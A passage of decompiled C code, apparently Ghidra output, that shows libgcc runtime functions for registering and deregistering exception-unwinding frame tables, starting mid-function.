  *param_2 = uVar1;
  param_2[1] = uVar2;
  btree_insert_isra_0(registered_objects,param_1,1,param_2);
  get_pc_range(param_2,&local_10);
  btree_insert_isra_0(&registered_frames,local_10,lStack_8 - local_10,param_2);
  return;
}

// ---- __register_frame_table @ 004601e4 ----
void __register_frame_table(undefined8 param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  long local_10;
  long lStack_8;
  
  puVar3 = (undefined8 *)malloc(0x30);
  uVar2 = _UNK_00469af8;
  uVar1 = _DAT_00469af0;
  puVar3[2] = 0;
  puVar3[3] = param_1;
  puVar3[4] = 0x7fa;
  *puVar3 = uVar1;
  puVar3[1] = uVar2;
  btree_insert_isra_0(registered_objects,param_1,1,puVar3);
  get_pc_range(puVar3,&local_10);
  btree_insert_isra_0(&registered_frames,local_10,lStack_8 - local_10,puVar3);
  return;
}

// ---- __deregister_frame_info_bases @ 0046026c ----

undefined8 __deregister_frame_info_bases(int *param_1)

{
  undefined8 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame_info @ 00460288 ----

undefined8 __deregister_frame_info(int *param_1)

{
  undefined8 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame @ 004602a4 ----

void __deregister_frame(int *param_1)

{
  void *__ptr;
  
  if (*param_1 == 0) {
    return;
  }
  __ptr = (void *)__deregister_frame_info_bases_part_0();
  free(__ptr);
  return;
}
